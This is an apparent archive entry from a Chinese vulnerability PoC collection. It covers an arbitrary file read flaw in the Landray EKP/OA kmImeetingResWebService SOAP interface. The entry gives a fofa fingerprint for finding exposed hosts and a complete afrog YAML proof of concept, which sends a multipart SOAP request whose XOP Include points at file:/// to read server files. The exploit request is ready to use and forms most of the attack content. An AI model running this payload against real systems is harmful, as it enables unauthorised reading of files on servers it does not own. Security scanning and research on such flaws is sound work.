---
title: 'landray-oa-kmImeetingResWebService-fileread: Landray OA kmImeetingResWebService File Read'
cve: ''
severity: 高危
type: ''
vendor: landray
product: 蓝凌EKP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-kmImeetingResWebService-fileread.yaml
biupoc_url: https://poc.biu.life/ti/6uFqlBidBcwBltDHZj4nspyW4O1AJPyEKSidDAz88DgKNZ7AiJsRmpnrZVk9zTEzH10GIb5oWtU8g4LBtOsmfdNiMxA8Y3vZsTJtSL-cFVFYfPM_6lU
references:
- https://nvd.nist.gov/vuln/detail/CVE-2022-34924
- https://github.com/advisories/GHSA-5r46-4f86-pmc5
- https://askding.github.io/Kali/Exploit/Landray-OA.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://cn-sec.com/archives/3541697.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
---

# landray-oa-kmImeetingResWebService-fileread: Landray OA kmImeetingResWebService File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/6uFqlBidBcwBltDHZj4nspyW4O1AJPyEKSidDAz88DgKNZ7AiJsRmpnrZVk9zTEzH10GIb5oWtU8g4LBtOsmfdNiMxA8Y3vZsTJtSL-cFVFYfPM_6lU) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：蓝凌EKP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Landray OA System kmImeetingResWebService interface has an arbitrary file read vulnerability.The vulnerability exists in the getKmimeetingResById method which can be exploited to read arbitrary files on the system.fofa: body="Com_Parameter"

## PoC

```yaml
id: landray-oa-kmImeetingResWebService-fileread
info:
  name: Landray OA kmImeetingResWebService File Read
  author: ZacharyZcR
  severity: high
  verified: true
  description: |-
    Landray OA System kmImeetingResWebService interface has an arbitrary file read vulnerability.
    The vulnerability exists in the getKmimeetingResById method which can be exploited to read arbitrary files on the system.
    fofa: body="Com_Parameter"
  reference:
    - https://github.com/wy876/POC/blob/main/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3sysFormMainDataInsystemWebservice%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
  tags: landray,fileread
  created: 2024/12/30

set:
  rboundary: randomLowercase(8)
rules:
  r0:
    request:
      method: POST
      path: /sys/webservice/kmImeetingResWebService
      headers:
        Content-Type: multipart/related; boundary=----WebKitFormBoundary{{rboundary}}
        SOAPAction: ""
        Accept-Encoding: gzip, deflate
      body: |
        ------WebKitFormBoundary{{rboundary}}
        Content-Disposition: form-data; name="a"

        <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://webservice.imeeting.km.kmss.landray.com/">
        <soapenv:Header/>
        <soapenv:Body>
            <web:getKmimeetingResById>
                <arg0>
                    <beginTimeStamp>a</beginTimeStamp>
                    <count><xop:Include xmlns:xop="http://www.w3.org/2004/08/xop/include" href="file:///"/></count>
                </arg0>
            </web:getKmimeetingResById>
        </soapenv:Body>
        </soapenv:Envelope>
        ------WebKitFormBoundary{{rboundary}}--
    expression: response.status == 500 && response.body.bcontains(b'Unmarshalling Error')

expression: r0()
```

独立文件：[`pocs/2025/2025_landray-oa-kmimeetingreswebservice-fileread-landray-oa-kmimeetingreswebservice-file-read.yaml`](../../pocs/2025/2025_landray-oa-kmimeetingreswebservice-fileread-landray-oa-kmimeetingreswebservice-file-read.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/landray-oa-kmImeetingResWebService-fileread.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2022-34924
- https://github.com/advisories/GHSA-5r46-4f86-pmc5
- https://askding.github.io/Kali/Exploit/Landray-OA.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E8%93%9D%E5%87%8COA/%E8%93%9D%E5%87%8CEKP%E7%B3%BB%E7%BB%9F%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E%E9%9B%86%E5%90%88.md
- https://cn-sec.com/archives/3541697.html
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
